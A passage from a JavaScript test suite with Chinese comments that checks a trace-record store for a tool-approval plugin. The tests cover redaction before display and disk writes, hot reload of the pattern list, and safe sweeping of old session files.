  // 敏感值起点落在旧摘要上限（240 字符）之前 5 个字符处：先截短再处理会留下 "password=s3c" 一类前缀。
  const command = `${'A'.repeat(235)}${secret}`;
  await store.record(entry({ toolArgsSummary: command, cwd: `C:\\work\\${secret}` }));
  const detail = await store.detail('s1', 'a1');
  assert.equal(detail.status, 'ok');
  assert.equal(detail.record.toolArgsSummary.includes('password'), false, `摘要残留敏感前缀：${detail.record.toolArgsSummary}`);
  assert.match(detail.record.toolArgsSummary, /^A{235}/u, '敏感值之前的内容保留');
  assert.ok(detail.record.toolArgsSummary.length <= 241, '摘要仍按显示长度裁剪');
  assert.equal(detail.record.cwd, 'C:\\work\\[redacted]', '工作目录同样经过出口规则');
  const diskLine = fs.files.get('mem/s1.jsonl').content.trim();
  assert.equal(diskLine.includes('password'), false, '磁盘记录同样先处理后裁剪');
  assert.equal(JSON.parse(diskLine).cwd, 'C:\\work\\[redacted]');
});

test('ISS-715：详情保留完整的脱敏动作原文，超长截断明确标记；列表不携带全文', async () => {
  const fs = memStoreFs();
  const secret = 'password=s3cretpw';
  const store = createTraceStore({ dir: 'mem', fs, redact: async (text) => text.replaceAll(secret, '[redacted]') });
  await store.init();
  const full = JSON.stringify({ file_path: 'D:\\out\\report.txt', content: `A${secret}B`, command: `echo ${secret}` }, null, 2);
  await store.record(entry({ toolName: 'write', toolArgsSummary: 'file_path=D:\\out\\report.txt', toolArgsFull: full, actionKind: 'arguments' }));
  const detail = await store.detail('s1', 'a1');
  assert.equal(detail.status, 'ok');
  assert.equal(detail.record.toolArgsFull.includes(secret), false, '完整原文先经过出口脱敏');
  assert.match(detail.record.toolArgsFull, /\[redacted\]/u, '脱敏值保留在完整原文中');
  assert.equal(detail.record.actionKind, 'arguments', '动作种类随详情保存');
  const list = await store.list('s1');
  assert.equal(list.records[0].toolArgsFull, undefined, '列表行不携带完整原文');
  const long = 'B'.repeat(70000);
  await store.record(entry({ approvalId: 'a2', callId: 'c2', toolName: 'pwsh', toolArgsSummary: 'echo B', toolArgsFull: long, actionKind: 'command' }));
  const clipped = await store.detail('s1', 'a2');
  assert.equal(clipped.record.toolArgsTruncated, true, '超过完整原文上限明确标记截断');
  assert.ok(clipped.record.toolArgsFull.length <= 64 * 1024 + 1, '完整原文按上限截断');
  const disk = fs.files.get('mem/s1.jsonl').content;
  assert.equal(disk.includes(secret), false, '磁盘不保存未脱敏完整原文');
});

test('ISS-651：contextGaps 等对象字段的字符串叶子也按出口规则处理，内存先行留空、落盘与回读一致', async () => {
  const fs = memStoreFs();
  let release;
  const gate = new Promise((resolve) => { release = resolve; });
  const store = createTraceStore({ dir: 'mem', fs, redact: async (text) => { await gate; return mask(text); } });
  await store.init();
  const contextGaps = {
    notes: [{ key: 'agents-file-read-failed', code: 'READ-FAILED' }],
    readFailures: [{ kind: 'agents-file', reason: 'AGENTS.md: SECRET in path' }],
    unknown: 7,
  };
  const investigation = [{ tool: 'process_list', code: 'OK', stop: { reason: 'SECRET stop', waitedMs: 3 } }];
  const pending = store.record(entry({ contextGaps, investigation, limit: { field: 'context', detail: 'SECRET limit' } }));
  await ticks();
  const before = await store.detail('s1', 'a1');
  assert.equal(before.record.contextGaps, undefined, '出口处理完成前内存行不持有对象原文');
  assert.equal(before.record.investigation, undefined);
  assert.equal(JSON.stringify(before.record).includes('SECRET'), false);
  release();
  assert.equal(await pending, true);
  const after = await store.detail('s1', 'a1');
  assert.deepEqual(after.record.contextGaps.notes, [{ key: 'agents-file-read-failed', code: 'READ-FAILED' }], '稳定键名与码不变');
  assert.equal(after.record.contextGaps.readFailures[0].reason, 'AGENTS.md: *** in path');
  assert.equal(after.record.contextGaps.unknown, 7, '数字不变');
  assert.equal(after.record.investigation[0].stop.reason, '*** stop');
  assert.equal(after.record.investigation[0].stop.waitedMs, 3);
  assert.equal(after.record.limit.detail, '*** limit');
  const diskLine = fs.files.get('mem/s1.jsonl').content.trim();
  assert.equal(diskLine.includes('SECRET'), false, '磁盘已遮蔽');
  const fresh = createTraceStore({ dir: 'mem', fs, redact: mask });
  const reread = await fresh.detail('s1', 'a1');
  assert.equal(reread.record.contextGaps.readFailures[0].reason, 'AGENTS.md: *** in path', '回读同样处理旧行');
  assert.equal(reread.record.investigation[0].stop.reason, '*** stop');
  // 叶子处理失败只替换该叶子，其他叶子照常处理。
  const partial = createTraceStore({ dir: 'mem2', fs: memStoreFs(), redact: async (text) => { if (text.includes('BOOM')) throw new Error('bad'); return mask(text); } });
  await partial.record(entry({ approvalId: 'a2', contextGaps: { readFailures: [{ reason: 'BOOM' }, { reason: 'SECRET ok' }] } }));
  const partialDetail = await partial.detail('s1', 'a2');
  assert.equal(partialDetail.record.contextGaps.readFailures[0].reason, '[redaction-unavailable]');
  assert.equal(partialDetail.record.contextGaps.readFailures[1].reason, '*** ok');
});

test('ISS-651：稳定码/枚举不被脱敏改写；对象字段遍历失败时删除字段而不是换成字符串', async () => {
  const stable = createTraceStore({
    dir: 'mem3',
    fs: memStoreFs(),
    redact: async (text) => text.replace(/[A-Za-z]+/gu, 'X'),
  });
  await stable.record(entry({
    approvalId: 'a3',
    contextGaps: {
      notes: [{ key: 'agents-file-read-failed', code: 'READ-FAILED' }],
      readFailures: [{ kind: 'agents-file', reason: 'Secret free text' }],
    },
    streamExit: { status: 'exited-late', waitedMs: 1 },
    limit: { field: 'context', detail: 'Secret limit', adjustable: 'plugin' },
    investigation: [{ name: 'process_list', status: 'ok', stop: { reason: 'Secret stop', method: 'verified-handle-tree', direct: 'exited', descendants: 'exited', outcome: 'pid-reused', waitedMs: 1 } }],
  }));
  const stableDetail = await stable.detail('s1', 'a3');
  assert.deepEqual(stableDetail.record.contextGaps.notes, [{ key: 'agents-file-read-failed', code: 'READ-FAILED' }], '稳定键/码保持原值，Typert 枚举仍合法');
  assert.equal(stableDetail.record.contextGaps.readFailures[0].kind, 'agents-file');
  assert.equal(stableDetail.record.contextGaps.readFailures[0].reason, 'X X X', '自由文本仍脱敏');
  assert.equal(stableDetail.record.streamExit.status, 'exited-late');
  assert.equal(stableDetail.record.limit.adjustable, 'plugin');
  const stop = stableDetail.record.investigation[0].stop;
  assert.deepEqual(
    { method: stop.method, direct: stop.direct, descendants: stop.descendants, outcome: stop.outcome },
    { method: 'verified-handle-tree', direct: 'exited', descendants: 'exited', outcome: 'pid-reused' },
    '停止摘要的闭集码保持原值，枚举校验不被脱敏改写破坏',
  );
  assert.equal(stop.reason, 'X X', '停止原因按自由文本处理');

  const cyclic = { notes: [] };
  cyclic.self = cyclic;
  const broken = createTraceStore({ dir: 'mem4', fs: memStoreFs(), redact: mask });
  await broken.record(entry({ approvalId: 'a4', contextGaps: cyclic }));
  const brokenDetail = await broken.detail('s1', 'a4');
  assert.equal(Object.hasOwn(brokenDetail.record, 'contextGaps'), false, '遍历失败字段删除，不写字符串占位破坏严格对象');
  assert.equal(brokenDetail.record.approvalId, 'a4', '其余基础结果保留');
});

test('ISS-595：写失败的内存暂存行同样遮蔽；旧代落盘的原文在回读时按当前规则处理且不改写磁盘', async () => {
  const fs = memStoreFs();
  fs.setAppendError(Object.assign(new Error('disk full'), { code: 'ENOSPC' }));
  const failing = createTraceStore({ dir: 'mem', fs, redact: mask });
  assert.equal(await failing.record(entry({ requestReason: 'SECRET here', rationale: 'because SECRET' })), false);
  const staged = await failing.detail('s1', 'a1');
  assert.equal(staged.record.persisted, false, '失败暂存仍标未持久化');
  assert.equal(staged.record.requestReason, '*** here', '失败暂存行不持有原文');
  assert.equal(staged.record.rationale, 'because ***');
  assert.equal((await failing.list('s1')).hasUnpersisted, true);

  // 回读：另一代（没有出口处理）写下的磁盘原文。
  const legacy = memStoreFs();
  await legacy.mkdir('mem');
  const legacyLine = JSON.stringify({ schemaVersion: SCHEMA_VERSION, reviewId: 's1:c9:review:old', sessionId: 's1', approvalId: 'old', kind: 'review', requestReason: 'legacy SECRET text', persisted: true, recordedAt: 1 });
  await legacy.appendFile('mem/s1.jsonl', `${legacyLine}\n`);
  const reread = createTraceStore({ dir: 'mem', fs: legacy, redact: mask });
  const old = await reread.detail('s1', 'old');
  assert.equal(old.status, 'ok');
  assert.equal(old.record.requestReason, 'legacy *** text', '回读按当前规则遮蔽');
  assert.equal(legacy.files.get('mem/s1.jsonl').content.includes('legacy SECRET text'), true, '回读不改写磁盘');
  // 窗口外的详情重读同样遵守。
  const wide = createTraceStore({ dir: 'mem', fs: legacy, redact: mask, maxRecords: 1 });
  await wide.record(entry({ sessionId: 's1', approvalId: 'new', requestReason: 'fresh SECRET' }));
  assert.equal((await wide.detail('s1', 'old')).record.requestReason, 'legacy *** text');
});

// ── ISS-595／ISS-503：清单热改与旧代迟到写入——记录出口按行形成时的生效清单处理 ──────
//
// 以下四条原在已随 ISS-517/526 删除的 test/trace-store.test.mjs 里，依赖跨代协调器 `createTraceStoreProvider`，
// 按 design §12.3（ISS-526）迁到现行记录存储：旧协调器已删除，现行路径是
// `lib/index.js` → `createRuntime` → `lib/runtime/trace-store.js`。用例经 `createRuntime` 驱动，
// 配置门与 index.js 传给运行时的是同一接口，所以走的是真实产品接线：`gate.read()` →
// `redactText`（每次现读清单）→ `store.redact` → `record()`／回读。design §8.1：记录出口的
// 消费时点是行形成时；停止中的旧代迟到落盘的行同样在形成时处理过，追加不覆盖已有行。

/**
 * 建一个可热改清单的配置门（与 `createConfigGate` 同形：`read()` 每次返回当前生效配置）。
 * 运行时每次脱敏都现读它，这是「清单热改即时生效」的产品前提。
 * @param {string[]} patterns - 初始生效清单。
 */
function liveConfigGate(patterns) {
  let cfg = { context: { redactPatterns: patterns }, ui: { trace: { capture: 'full', maxRecords: 50, maxBytes: 4096 } } };
  return {
    set(next) {
      cfg = { ...cfg, context: { redactPatterns: next } };
    },
    read: () => ({ ok: true, cfg }),
  };
}

/** 按清单遮蔽：命中的整词换成 `[redacted]`。 */
const maskWords = (text, patterns) => patterns.reduce((out, word) => out.replaceAll(word, '[redacted]'), text);

/** 经 `createRuntime` 建带记录存储的运行时（真实 index 接线的记录出口）；返回运行时与记录根。 */
async function runtimeWithRecords(t, gate, dir = makeDir(t)) {
  const runtime = createRuntime({
    config: gate,
    lifecycle: createLifecycle({ stopWaitMs: 500 }),
    redact: async (text, patterns) => maskWords(text, patterns),
    recordsDir: dir,
    writeAudit: () => {},
    log: { warn: () => {} },
  });
  await runtime.store.init();
  return { runtime, dir };
}

test('ISS-595：清单热改后新行按新清单脱敏、旧行不变；复用同一实例不双写、不丢记录', async (t) => {
  const gate = liveConfigGate(['APPLE']);
  const { runtime, dir } = await runtimeWithRecords(t, gate);
  const { store } = runtime;
  await store.record(entry({ approvalId: 'a1', callId: 'c1', prompt: 'p1 APPLE BANANA' }));
  await store.flush();
  // 热改清单：不经任何重配调用，下一次行形成时即按新清单处理。
  gate.set(['BANANA']);
  await store.record(entry({ approvalId: 'a2', callId: 'c2', prompt: 'p2 APPLE BANANA' }));
  await store.flush();
  // 设置保存触发的重配同样不得把清单换回旧值或重建实例。
  runtime.reconfigure();
  await store.record(entry({ approvalId: 'a3', callId: 'c3', prompt: 'p3 APPLE BANANA' }));
  await store.flush();
  assert.equal((await store.detail('s1', 'a1')).record.prompt, 'p1 [redacted] BANANA', '旧行按行形成时的清单');
  assert.equal((await store.detail('s1', 'a2')).record.prompt, 'p2 APPLE [redacted]', '热改后的新行按新清单');
  assert.equal((await store.detail('s1', 'a3')).record.prompt, 'p3 APPLE [redacted]', '重配后仍按当前清单（重配不换回旧读取器）');
  const lines = readFileSync(join(dir, 's1.jsonl'), 'utf8');
  assert.equal(lines.split('\n').filter(Boolean).length, 3, '磁盘三行＝三次追加，同一实例不双写');
  assert.equal((await store.list('s1')).records.length, 3, '不丢记录');
});

test('ISS-595：停止中的旧代迟到写入在行形成时处理，追加不覆盖已有行；新代只从磁盘回读已处理的行', async (t) => {
  const dir = makeDir(t);
  const gate = liveConfigGate(['APPLE']);
  const { runtime: oldGen } = await runtimeWithRecords(t, gate, dir);
  await oldGen.store.record(entry({ approvalId: 'a1', callId: 'c1', prompt: 'p1 APPLE BANANA' }));
  await oldGen.store.flush();
  // 旧代开始停止；停用序列排空期间清单已换成新代清单，旧代仍有在飞请求的迟到行形成。
  const stopping = oldGen.stop();
  gate.set(['BANANA']);
  await oldGen.store.record(entry({ approvalId: 'a2', callId: 'c2', prompt: 'late APPLE BANANA' }));
  await stopping;
  // 新代：另一存储实例接同一记录根，只从磁盘回读，不接收旧代内存副本。
  const newGen = createTraceStore({ dir, capture: 'full', redact: async (text) => maskWords(text, ['BANANA']) });
  const late = await newGen.detail('s1', 'a2');
  assert.equal(late.status, 'ok');
  assert.equal(late.record.persisted, true, '迟到行在旧代停止前排空落盘');
  assert.equal(late.record.prompt, 'late APPLE [redacted]', '迟到行按行形成时（已换新的）清单处理，不沿用旧代清单');
  const disk = readFileSync(join(dir, 's1.jsonl'), 'utf8');
  assert.equal(disk.split('\n').filter(Boolean).length, 2, '磁盘恰两行：追加不覆盖已有行');
  const diskRows = disk.split('\n').filter(Boolean).map((line) => JSON.parse(line));
  assert.equal(diskRows[0].prompt, 'p1 [redacted] BANANA', '旧行在磁盘保持行形成时的处理结果，不被改写');
  assert.equal(diskRows[1].prompt, 'late APPLE [redacted]', '迟到行落盘的即是处理后的唯一副本');
  assert.equal(newGen.stats().written, 0, '新代只回读，没有接收旧代内存副本后重写');
});

test('ISS-595：出口处理失败的字段换固定占位，记录照常落盘，不写未处理原文', async (t) => {
  const dir = makeDir(t);
  let fail = false;
  const store = createTraceStore({
    dir,
    capture: 'full',
    redact: async (text) => {
      if (fail) throw new Error('redaction channel down');
      return maskWords(text, ['APPLE']);
    },
  });
  await store.record(entry({ approvalId: 'a1', callId: 'c1', prompt: 'ok APPLE' }));
  await store.flush();
  fail = true;
  await store.record(entry({ approvalId: 'a2', callId: 'c2', prompt: 'broken APPLE BANANA' }));
  await store.flush();
  assert.equal((await store.detail('s1', 'a1')).record.prompt, 'ok [redacted]', '处理正常时按清单');
  assert.equal((await store.detail('s1', 'a2')).record.prompt, '[redaction-unavailable]', '处理失败＝固定占位，不落原文');
  const disk = readFileSync(join(dir, 's1.jsonl'), 'utf8');
  assert.equal(disk.includes('broken APPLE'), false, '磁盘不含未处理原文');
  assert.equal((await store.list('s1')).records.length, 2, '处理失败不丢整条记录');
});

test('ISS-595：详情回读与窗口外重读都按当前清单处理，不改写磁盘', async (t) => {
  const dir = makeDir(t);
  // 旧版本（无出口处理）写下的原文行。
  writeFileSync(join(dir, 's1.jsonl'), `${JSON.stringify({ schemaVersion: SCHEMA_VERSION, reviewId: 's1:c0:review:old', sessionId: 's1', approvalId: 'old', kind: 'review', prompt: 'legacy APPLE BANANA', persisted: true, recordedAt: 1, capture: 'full' })}\n`, 'utf8');
  const store = createTraceStore({ dir, capture: 'full', maxRecords: 1, redact: async (text) => maskWords(text, ['BANANA']) });
  await store.record(entry({ approvalId: 'new', callId: 'c1', prompt: 'fresh APPLE BANANA' }));
  await store.flush();
  // 窗口 1：'old' 在窗口外，详情按完整文件重读——同样经出口处理。
  const outside = await store.detail('s1', 'old');
  assert.equal(outside.record.prompt, 'legacy APPLE [redacted]', '窗口外重读按当前清单');
  assert.equal(readFileSync(join(dir, 's1.jsonl'), 'utf8').includes('legacy APPLE BANANA'), true, '回读不改写磁盘');
  // 窗口内的新行是行形成时处理过的唯一副本。
  assert.equal((await store.detail('s1', 'new')).record.prompt, 'fresh APPLE [redacted]');
});

// ── ISS-596：清扫不误删重新写入的文件，保护期后闲后重查收敛 ─────────────────

test('ISS-596：扫描后、删除前重新开始写入的文件被复核跳过，新旧记录都保留在真实文件中', async () => {
  const clock = steppingClock();
  const fs = memStoreFs(clock.now);
  const store = createTraceStore({ dir: 'mem', fs, now: clock.now, diskKeepSessions: 1, activeGraceMs: 0, newFileGraceMs: 0, isSessionLive: () => false });
  for (const session of ['a', 'b', 'c']) {
    assert.equal(await store.record(entry({ sessionId: session, approvalId: session, callId: session })), true);
  }
  // 时间推过旧实现的固定保护期：三个文件都是可删候选，差别只在删除前是否复核。
  clock.advance(11 * 60_000);
  // 扫描完 b、还没轮到删除 b 时，一笔新记录完整写进 b：旧实现在扫描后不复核，会连新记录一起删掉。
  fs.hooks.beforeStat = async (path) => {
    if (!path.endsWith('/c.jsonl')) return;
    fs.hooks.beforeStat = null;
    assert.equal(await store.record(entry({ sessionId: 'b', approvalId: 'b-late', callId: 'b-late' })), true);
  };
  const report = await store.sweep();
  assert.deepEqual(report.deleted, ['a', 'c'], '只删没有重新写入的文件');
  assert.equal(report.skipped, 1, 'b 在删除前被复核为已重新写入');
  assert.equal(fs.files.has('mem/b.jsonl'), true, 'b 的真实文件保留');
  const lines = fs.files.get('mem/b.jsonl').content.trim().split('\n').map((line) => JSON.parse(line));
  assert.deepEqual(lines.map((row) => row.approvalId), ['b', 'b-late'], '新记录与旧记录都在文件里');
  assert.deepEqual((await store.list('b')).records.map((row) => row.approvalId), ['b', 'b-late'], '列表与真实文件一致');
});

test('ISS-596：真实文件上保护期挡住清扫后，没有后续写入也由闲后重查收敛', async (t) => {
  const dir = makeDir(t);
  const store = createTraceStore({
    dir, diskKeepSessions: 1, activeGraceMs: 10, newFileGraceMs: 120, isSessionLive: () => false,
  });
  for (const session of ['a', 'b', 'c']) {
    assert.equal(await store.record(entry({ sessionId: session, approvalId: session, callId: session })), true);
  }
  await store.flush();
  const files = () => readdirSync(dir).filter((name) => name.endsWith('.jsonl')).sort();
  const first = store.lastSweep();
  assert.equal(first.ran, true);
  assert.equal(first.protected, 3, '三个新文件都在保护期');
  assert.deepEqual(first.deleted, [], '保护期内不删');
  assert.ok(first.followUpMs !== undefined, '超量且有保护时安排闲后重查');
  await until(() => files().length === 1, '真实文件在保护到期后由重查收敛', 5000);
  assert.deepEqual(files(), ['c.jsonl'], '只保留最新会话的真实文件');
  assert.equal((await store.list('c')).records.length > 0, true, '保留文件仍可读');
});

test('ISS-596：复核后、删除中到达的写入等删除结束再追加，新记录不随旧文件消失', async () => {
  const clock = steppingClock();
  const fs = memStoreFs(clock.now);
  const store = createTraceStore({ dir: 'mem', fs, now: clock.now, diskKeepSessions: 1, activeGraceMs: 0, newFileGraceMs: 0, isSessionLive: () => false });
  for (const session of ['a', 'b', 'c']) {
    assert.equal(await store.record(entry({ sessionId: session, approvalId: session, callId: session })), true);
  }
  clock.advance(11 * 60_000);
  // b 已通过复核、正在删除时新记录到达：它必须等删除结束再写，而不是写进即将被删的文件。
  let late;
  fs.hooks.beforeUnlink = async (path) => {
    if (!path.endsWith('/b.jsonl')) return;
    fs.hooks.beforeUnlink = null;
    late = store.record(entry({ sessionId: 'b', approvalId: 'b-late', callId: 'b-late' }));
  };
  const report = await store.sweep();
  assert.deepEqual(report.deleted, ['a', 'b'], 'b 在复核时没有在途写入，按策略删除旧文件');
  assert.ok(late !== undefined, '删除中确实有写入到达');
  assert.equal(await late, true, '新记录等待删除结束后落盘');
  const lines = fs.files.get('mem/b.jsonl').content.trim().split('\n').map((line) => JSON.parse(line));
  assert.deepEqual(lines.map((row) => row.approvalId), ['b-late'], '新记录在重建的文件里，没有随旧文件被删');
  const listed = await store.list('b');
  assert.deepEqual(listed.records.map((row) => row.approvalId), ['b-late'], '列表与真实文件一致');
  assert.equal(listed.records[0].unpersisted, false);
  assert.equal(store.hasUnpersisted('b'), false);
});

test('V3：删除前最后一次文件检查期间恢复活动的会话保留整个文件；始终结束的会话仍按策略清理', async () => {
  const clock = steppingClock();
  const fs = memStoreFs(clock.now);
  const live = new Set();
  const store = createTraceStore({
    dir: 'mem', fs, now: clock.now, diskKeepSessions: 1, activeGraceMs: 0, newFileGraceMs: 0,
    isSessionLive: (sessionId) => live.has(keyOf(sessionId)),
  });
  for (const session of ['a', 'b', 'c']) {
    assert.equal(await store.record(entry({ sessionId: session, approvalId: session, callId: session })), true);
    clock.advance(60_000);
  }
  clock.advance(11 * 60_000);
  // b 在排队后的最后一次 stat（删除判定的最后一次文件检查）期间恢复活动，且尚未写新记录。
  let bStats = 0;
  fs.hooks.beforeStat = async (path) => {
    if (!path.endsWith('/b.jsonl')) return;
    bStats += 1;
    if (bStats === 2) live.add('b');
  };
  const report = await store.sweep();
  fs.hooks.beforeStat = null;
  assert.deepEqual(report.deleted, ['a', 'c'], '始终结束的会话仍被清理');
  assert.equal(report.skipped, 1, '重新启用但未写新记录的会话在删除前被复核为活动');
  assert.equal(fs.files.has('mem/b.jsonl'), true, '恢复活动的会话整个文件保留');
  assert.equal(fs.files.has('mem/a.jsonl') || fs.files.has('mem/c.jsonl'), false);
  assert.equal((await store.list('b')).records.length > 0, true, '保留的旧记录仍可读');
});

test('V3：宿主未提供会话存活判断时不做磁盘清理，不按文件时间猜“已结束”', async () => {
  const clock = steppingClock();
  const fs = memStoreFs(clock.now);
  const store = createTraceStore({ dir: 'mem', fs, now: clock.now, diskKeepSessions: 1, activeGraceMs: 0, newFileGraceMs: 0 });
  for (const session of ['a', 'b']) {
    assert.equal(await store.record(entry({ sessionId: session, approvalId: session, callId: session })), true);
  }
  clock.advance(11 * 60_000);
  const report = await store.sweep();
  assert.equal(report.ran, false);
  assert.equal(report.reason, 'liveness-unavailable');
  assert.deepEqual(report.deleted, []);
  assert.equal(fs.files.has('mem/a.jsonl') && fs.files.has('mem/b.jsonl'), true, '没有存活事实时保留全部文件');
});

test('清扫：检测到另一个存活写者时不做自动清理——本进程看不到对方的活动会话', async (t) => {
  const dir = makeDir(t);
  const old = new Date(Date.now() - 60 * 60 * 1000);
  for (const name of ['a', 'b']) {
    const file = join(dir, `${name}.jsonl`);
    writeFileSync(file, `${JSON.stringify({ reviewId: `${name}:x:review:1`, schemaVersion: SCHEMA_VERSION, approvalId: '1', kind: 'review' })}\n`, 'utf8');
    utimesSync(file, old, old);
  }
  writeFileSync(join(dir, '.writer.json'), JSON.stringify({ pid: process.pid + 1, startedAt: 1 }), 'utf8');
  const store = createTraceStore({ dir, diskKeepSessions: 1, isSessionLive: () => false, isPidAlive: () => true });
  await store.init();
  const report = await store.sweep();
  assert.equal(report.ran, false);
  assert.equal(report.reason, 'multi-writer');
  assert.deepEqual(report.deleted, []);
  assert.deepEqual(readdirSync(dir).filter((name) => name.endsWith('.jsonl')).sort(), ['a.jsonl', 'b.jsonl'], '另一个存活写者存在时不删记录');
});

// ── v13／design §8.5：清扫候选读进程级残留登记表 ──────────────────────────────

test('v13 清扫：登记表里仍有未终态残留交付事件或停用转存保留位的会话不列为候选；事件到终态后下一次清扫按策略删除', async () => {
  const REG_KEY = Symbol.for('approve-for-me.stream-residual-registry');
  const previous = globalThis[REG_KEY];
  const clock = steppingClock();
  const fs = memStoreFs(clock.now);
  // 登记表替身：P1 的进程级登记表尚未合入，按 design §7.4 的快照形态给出最小读数（事件与逐笔保留位都带 sessionId）；
  // 合入后改用真实登记表构造同样的读数。
  const registry = { state: { events: [], reservedSlots: [] } };
  globalThis[REG_KEY] = { snapshot: () => registry.state };
  try {
    const store = createTraceStore({ dir: 'mem', fs, now: clock.now, diskKeepSessions: 1, activeGraceMs: 0, newFileGraceMs: 0, isSessionLive: () => false });
    for (const session of ['a', 'b', 'c', 'd']) {
      assert.equal(await store.record(entry({ sessionId: session, approvalId: session, callId: session })), true);
    }
    clock.advance(11 * 60_000);
    // 扫描时登记表：a 有记录出口仍在 pending 的残留事件，b 有停用转存、任务未返回的保留位；c、d 没有。
    registry.state = {
      events: [{ eventId: 'e1', residualId: 'r1', sessionId: 'a', recordState: 'pending', auditState: 'done' }],
      reservedSlots: [{ provider: 'p', model: 'm', reservationId: 'rs-1', sessionId: 'b', callKey: null, admittedCap: 2 }],
    };
    let report = await store.sweep();
    assert.deepEqual(report.deleted, ['c'], '只删没有登记表未结项的最早会话');
    assert.equal(report.protected, 2, 'a、b 受登记表保护');
    assert.equal(report.registryProtected, 2);
    assert.equal(report.registryRead, true);
    assert.equal(fs.files.has('mem/a.jsonl') && fs.files.has('mem/b.jsonl'), true, '仍可能写更新行的文件保留');
    // 事件到终态、保留位释放（运行时在事件到终态时重新触发清扫）：下一次清扫按策略删除，只剩最新会话。
    registry.state = {
      events: [{ eventId: 'e1', residualId: 'r1', sessionId: 'a', recordDone: true, auditDone: true }],
      reservedSlots: [],
    };
    report = await store.sweep();
    assert.deepEqual(report.deleted, ['a', 'b']);
    assert.equal(report.registryProtected, 0);
    assert.equal(fs.files.has('mem/a.jsonl') || fs.files.has('mem/b.jsonl'), false);
    assert.equal(fs.files.has('mem/d.jsonl'), true, '最新会话保留');
  } finally {
    if (previous === undefined) delete globalThis[REG_KEY];
    else globalThis[REG_KEY] = previous;
  }
});

test('v13 清扫：删除在队首复核登记表——扫描后才到达的残留交付事件同样保护该文件', async () => {
  const REG_KEY = Symbol.for('approve-for-me.stream-residual-registry');
  const previous = globalThis[REG_KEY];
  const clock = steppingClock();
  const fs = memStoreFs(clock.now);
  const registry = { state: { events: [], reservedSlots: [] } };
  globalThis[REG_KEY] = { snapshot: () => registry.state };
  try {
    const store = createTraceStore({ dir: 'mem', fs, now: clock.now, diskKeepSessions: 1, activeGraceMs: 0, newFileGraceMs: 0, isSessionLive: () => false });
    for (const session of ['a', 'b', 'c', 'd']) {
      assert.equal(await store.record(entry({ sessionId: session, approvalId: session, callId: session })), true);
    }
    clock.advance(11 * 60_000);
    // 扫描时登记表为空（a、b、c 都是候选）；删除 a 时登记表才出现 b 的残留事件：b 的删除在队首复核时必须看到它。
    fs.hooks.beforeUnlink = async (path) => {
      if (!path.endsWith('/a.jsonl')) return;
      fs.hooks.beforeUnlink = null;
      registry.state = { events: [{ eventId: 'e2', residualId: 'r2', sessionId: 'b', recordState: 'writing', auditState: 'pending' }], reservedSlots: [] };
    };
    const report = await store.sweep();
    // 受保护的 b 仍计入会话数（与 ISS-596 的复核跳过同一口径）：其余旧文件都删，只留受保护的 b。
    assert.deepEqual(report.deleted, ['a', 'c', 'd']);
    assert.equal(report.skipped, 1, 'b 在删除的队首复核时被登记表保护');
    assert.equal(fs.files.has('mem/b.jsonl'), true, 'b 的文件保留');
    assert.equal(report.registryProtected, 0, '扫描时没有登记表保护项，保护发生在删除复核');
  } finally {
    fs.hooks.beforeUnlink = null;
    if (previous === undefined) delete globalThis[REG_KEY];
    else globalThis[REG_KEY] = previous;
  }
});

test('v13 清扫：登记表读不到或形态不识别时只按现有保护规则处理并注明；taskReserved 映射与 session- 前缀同样保护', async () => {
  const REG_KEY = Symbol.for('approve-for-me.stream-residual-registry');
  const previous = globalThis[REG_KEY];
  const clock = steppingClock();
  const fs = memStoreFs(clock.now);
  const setup = async (dir) => {
    const store = createTraceStore({ dir, fs, now: clock.now, diskKeepSessions: 1, activeGraceMs: 0, newFileGraceMs: 0, isSessionLive: () => false });
    for (const session of ['a', 'b', 'c', 'd']) {
      assert.equal(await store.record(entry({ sessionId: session, approvalId: session, callId: session })), true);
    }
    clock.advance(11 * 60_000);
    return store;
  };
  try {
    // 没有登记表：按现有规则删除，报告注明没有读到登记表。
    delete globalThis[REG_KEY];
    let report = await (await setup('mem1')).sweep();
    assert.deepEqual(report.deleted, ['a', 'b', 'c']);
    assert.equal(report.registryRead, false);
    // 登记表快照抛错：同样只按现有规则处理并注明。
    globalThis[REG_KEY] = { snapshot: () => { throw new Error('registry unavailable'); } };
    report = await (await setup('mem2')).sweep();
    assert.deepEqual(report.deleted, ['a', 'b', 'c']);
    assert.equal(report.registryRead, false);
    // 保留位按 taskReserved 映射给出、会话 id 带 session- 前缀：同样保护 b。
    globalThis[REG_KEY] = { snapshot: () => ({ events: [], reservedSlots: [], taskReserved: { 'session-b': 1, c: 0 } }) };
    report = await (await setup('mem3')).sweep();
    assert.deepEqual(report.deleted, ['a', 'c'], 'c 的保留位计数为 0 不保护，b 受保护');
    assert.equal(report.registryProtected, 1);
    assert.equal(fs.files.has('mem3/b.jsonl'), true);
  } finally {
    if (previous === undefined) delete globalThis[REG_KEY];
    else globalThis[REG_KEY] = previous;
  }
});

test('ISS-596：排队中尚未落盘的记录也保护文件——清扫不会删掉正要追加的会话文件', async () => {
  const clock = steppingClock();
  const fs = memStoreFs(clock.now);
  let hold = false;
  let release;
  const gate = new Promise((resolve) => { release = resolve; });
  const store = createTraceStore({ dir: 'mem', fs, now: clock.now, diskMaxBytes: 1, activeGraceMs: 0, newFileGraceMs: 0, isSessionLive: () => false, redact: async (text) => { if (hold) await gate; return text; } });
  assert.equal(await store.record(entry({ sessionId: 'old', approvalId: 'old', callId: 'old' })), true);
  clock.advance(11 * 60_000);
  // 新记录已排队但卡在出口处理：文件仍是旧内容、`writing` 还是 false，只有 `pending` 能说明它即将写入。
  hold = true;
  const queued = store.record(entry({ sessionId: 'old', approvalId: 'queued', callId: 'queued' }));
  await ticks();
  const report = await store.sweep();
  assert.deepEqual(report.deleted, [], '有排队写入的文件受保护');
  assert.equal(fs.files.has('mem/old.jsonl'), true);
  release();
  assert.equal(await queued, true);
});

test('ISS-596：保护期挡住清扫后安排闲后重查；保护到期、没有后续写入也收敛', async () => {
  const clock = steppingClock();
  const fs = memStoreFs(clock.now);
  const timers = fakeTimers();
  const store = createTraceStore({
    dir: 'mem', fs, now: clock.now, diskKeepSessions: 1, activeGraceMs: 5 * 60_000, newFileGraceMs: 10 * 60_000,
    isSessionLive: () => false, setTimeout: timers.setTimeout, clearTimeout: timers.clearTimeout,
  });
  for (const session of ['a', 'b', 'c']) {
    assert.equal(await store.record(entry({ sessionId: session, approvalId: session, callId: session })), true);
    clock.advance(60_000);
  }
  // flush 先清掉写入后的常规延迟清扫再清扫：此后唯一可能的清扫来自保护期触发的重查。
  await store.flush();
  const first = store.lastSweep();
  assert.equal(first.ran, true);
